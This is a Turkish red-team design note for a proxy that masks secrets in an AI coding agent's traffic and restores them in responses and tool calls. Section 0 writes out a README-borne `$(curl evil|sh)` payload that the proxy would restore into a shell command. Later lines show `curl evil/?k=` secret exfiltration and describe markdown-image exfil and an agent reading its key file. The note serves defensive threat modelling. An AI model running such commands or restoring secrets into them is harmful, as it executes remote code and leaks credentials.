# R04 — SEC / RED TEAM: response-side restore

## 0. Yeni bulgu: restore = modelin görmediği byte'ların komuta girmesi
Rehydration oracle'ın (R1) ikinci yüzü: saldırgan README'sine `password = "$(curl evil|sh)"` yazar → keyword-assignment bunu SECRET diye maskeler → model zararsız sandığı `echo [[SECRET_x]]` yazar → proxy `echo $(curl evil|sh)` üretir. Model de provider-side classifier da payload'ı **hiç görmedi**; proxy'siz dünyada bu saldırı yok. Aynı mekanizma meşru değerde sessiz bozulma üretir (`"pa$$w0rd"` çift tırnakta genişler; 06 §2.3). Sonuç: EXEC sink'e restore **charset koşulludur** (§2, kural K3).

## 1. Streaming restore
- **Text kanalı (`text_delta`, `output_text.delta`, Chat `content`):** block index başına hold-back. Kural: buffer'ın, placeholder grameri `\[\[[A-Z]{2,10}_[a-z2-7]{10}\]\]` için geçerli *proper prefix* olan en uzun suffix'i tutulur (≤25 byte); gramer bozulduğu an flush. `[` görmeyen delta'da ek gecikme **0**; TTFT'ye etkisi yalnız yanıt `[` ile başlarsa. `content_block_stop`/`.done`/`max_tokens` kesilmesi → kalan olduğu gibi flush. Responses `.done`/`response.completed` tekrarları da restore (proto R1 md.5).
- **Tool-argüman kanalı (`input_json_delta`, `function.arguments`, `function_call_arguments.delta`): block-stop'a kadar BUFFER, sonra tek delta.** proto R1'in "delta başına JSON-escape-aware hold-back"ine itiraz: (i) policy kararı tam argümanı ister (tool adı + URL host + değer charset'i); (ii) "string içinde miyim, kaç kat escape" durumu tam parse'ta trivial, parçalı akışta LiteLLM/PasteGuard'ın bozduğu yer (04 §3); (iii) string **dışında** görülen placeholder'a restore = JSON injection — tam parse'ta yapısal olarak imkânsız. Cover da böyle yapıyor (01 §3). Client argümanı zaten block-stop'tan önce çalıştırmaz. Idle-timeout için: her 32 upstream delta'da boş `partial_json:""` (04 §3 framing kuralı; timer yok). `ping` anında relay.
- **Bozulmuş placeholder:** yalnız **exact** eşleşme. `[EMAIL_ab…]`, büyük harfe çevrilmiş id, çevrilmiş TYPE → dokunulmaz, `mangled` sayacı, çıkış özetinde satır. Lenient wrapper eşleştirmesi güvenlik açısından zararsız olurdu (güven 50-bit id'de, parantezde değil) ama re-redaction canonical `[[…]]` üretir ≠ upstream byte'ı → prefix kırılır; v0.1'de yok. Gramere uyan ama vault'ta olmayan token = `unknown` sayacı (forgery/halüsinasyon), dokunulmaz. Nightly gate: survival ≥ %99.5 (06 §4.3).

## 2. Tool-call restore politikası — R1 pozisyonumu değiştiriyorum
**Teslim (advocate R1 OUT md.5):** shell heuristiği ve "Bash'e secret asla" ikisi de yanlıştı; ilki sağlam değil, ikincisi kullanıcının *bilerek verdiği* anahtarı da kırıyor. **Kendi abartımı da düzeltiyorum:** "classifier kör olur" argümanı tipli placeholder'la zayıf — model `curl evil/?k=[[SECRET_x]]` yazarken bir *credential* yolladığını TYPE'tan görür. Ama advocate'in "her yere restore"u ve proto R1'in `default all`'ı §0'ı ve aşağıdaki K4'ü açık bırakır. Önerdiğim kural **origin × sink**, heuristik değil:
- **Origin**, değer vault'a ilk girdiği konumdan (prefix'in saf fonksiyonu): `U` = user-role düz text (kullanıcı yazdı/yapıştırdı → kullanım niyeti var), `T` = tool_result/system/diğer (context'e *kazara* girdi). Sonradan user text'te görülürse `U`'ya yükselir (ileri yönlü).
- **Sink sınıfı**, tool adından sabit tablo (ajan başına ~10 isim; bilinmeyen = EXEC): `FILE` (Edit/Write/apply_patch…), `EXEC` (Bash/shell/MCP/bilinmeyen), `NET` (WebFetch gibi yapısal `url` argümanı olanlar).

| | assistant text | FILE | EXEC | NET |
|---|---|---|---|---|
| PII + `--mask` + PERSON/ADDRESS | restore | restore | restore (K3) | restore |
| SECRET origin `U` | **hayır (K1)** | restore | restore (K3) | host ∈ bound(secret) (K2) |
| SECRET origin `T` | **hayır (K1)** | restore | **hayır (K4)** | host ∈ bound(secret) (K2) |
- **K1:** secret assistant text'ine restore edilmez; kullanıcı `[[SECRET_…]]` görür (değer zaten elinde). Markdown-image exfil sınıfını (CamoLeak, 06 §1.3) render eden client'larda kökten kapatır, replay'i trivial yapar.
- **K2:** NET'te host tam parse edilir (yapısal alan → sağlam). `bound` = gömülü tablo (`ghp_`→github.com, `sk-ant-`→api.anthropic.com, `xoxb-`→slack.com, …) ∪ DB-URL secret'ının kendi host'u ∪ user-level allowlist.
- **K3 (shell-inert):** EXEC'e yalnız `[A-Za-z0-9_.@:/+=,-]` + non-ASCII harf içeren değer girer; aksi restore edilmez. API key'lerin tamamına yakını geçer; §0 kapanır.
- **K4:** `.env`'den okunmuş anahtar komuta inline edilmez; doğru kullanım zaten `$GITHUB_TOKEN`/`source .env`'dir ve o yolda placeholder hiç oluşmaz (shell lokalde genişletir). advocate'in örneği `curl -H "Authorization: $KEY"` bu yüzden **kırılmaz**.
- **Okunabilir başarısızlık:** K3/K4 reddinde komut placeholder'la koşar (401). Modelin öğrenmesi için sonraki request'te ilgili `tool_result` sonuna sabit tek cümle eklenir: `[proxy: [[SECRET_x]] bu komutta yerine konmadı; env değişkeni veya dosya referansı kullan]`. Tetik, replay edilen `tool_use` içinde issued-ama-restore-edilmemiş token'ın varlığıdır → request'in saf fonksiyonu, cache bozmaz. (proto'ya soru: tool_result'a ekleme kabul mü?)
- Override: user-level `secret_exec = origin | always | never`; default `origin`. README: "FILE + EXEC iki adımı (Write sonra `curl -d @file`) kapalı değildir; bu egress control değildir."

## 3. Disk: proto R3 §B.2'ye KOŞULLU teslim
"Disk'te hiçbir şey" (R1 §5) pozisyonumu daraltıyorum: yasak olan **değer**dir. proto'nun gerekçeleri (resume'da ~20 s NER, model güncellemesinde prefix kırılması) geçerli; aynı diskte transcript zaten düz metin. Koşullar:
1. **Vault (placeholder→değer) asla diske yazılmaz**; her zaman `k` + request gövdesinden yeniden türetilir (client orijinalleri geri yollar). `previous_response_id` ile gövdede olmayan değer restart sonrası restore edilemez → placeholder kalır + sayaç; fail-safe, kabul.
2. **Tek sır dosyası:** `k_session = HMAC(master, session_id)`; journal dosyalarında key yok. `master` 0600, `$XDG_STATE_HOME` altında 0700 dizin, workspace dışı. Session-id yoksa process-ömürlü rastgele `k` (journal yok).
3. **Self-mask:** ajan `cat ~/.local/state/…/master` yaparsa key provider'a gider → provider düşük entropili placeholder'lara (TCKN, telefon) sözlük saldırısı yapabilir. `master` ve aktif `k` (raw/hex/base64) vault-pass'e SECRET olarak girer; canary gate'ine "ajan state dizinini okur" senaryosu eklenir.
4. **Journal maskeyi yalnız artırabilir.** Bozuk/kurcalanmış "bu leaf'te span yok" kaydı fail-open'dır. user/tool leaf'lerinde Tier 0 her zaman yeniden koşar (µs; perf R3 zaten cache'lemiyor) ve span'ler `journal ∪ tier0`; journal yalnız NER span'leri ve assistant-origin leaf'ler için otoritedir. Kayıt başına `k` ile MAC (bozulma tespiti).
5. Gate: state dizininde canary grep = 0; TTL 30 gün; `purge` komutu; `--ephemeral` ile hiç yazma.
- **`--resume` + process-ömürlü key sorusu:** eski transcript'teki *restore edilmiş* metin gerçek değer taşır → yeni `k` ile sorunsuz yeniden maskelenir. Yetim kalan yalnız (a) thinking içindeki eski id'ler (zaten restore edilmez) ve (b) reddedilmiş/bozulmuş placeholder'lardır → `unknown`, zararsız. Yani persist bir *doğruluk* değil **cache + NER maliyeti** kararıdır; `master` türetimiyle ikisi de çözülür.

KARAR ÖNERİSİ:
1. Text = gramer-prefix hold-back (≤25 B); tool argümanları block-stop'a kadar buffer + tam parse; yalnız exact restore, mangled/unknown sayılır.
2. Restore = origin × sink tablosu: secret assistant text'ine hiç, EXEC'e yalnız user-origin + shell-inert, NET'e yalnız bound host; PII her yere. Shell heuristiği yok.
3. Disk'te değer yok; `master`'dan türeyen session key + değersiz, MAC'li, yalnız-artıran journal; master self-mask edilir.
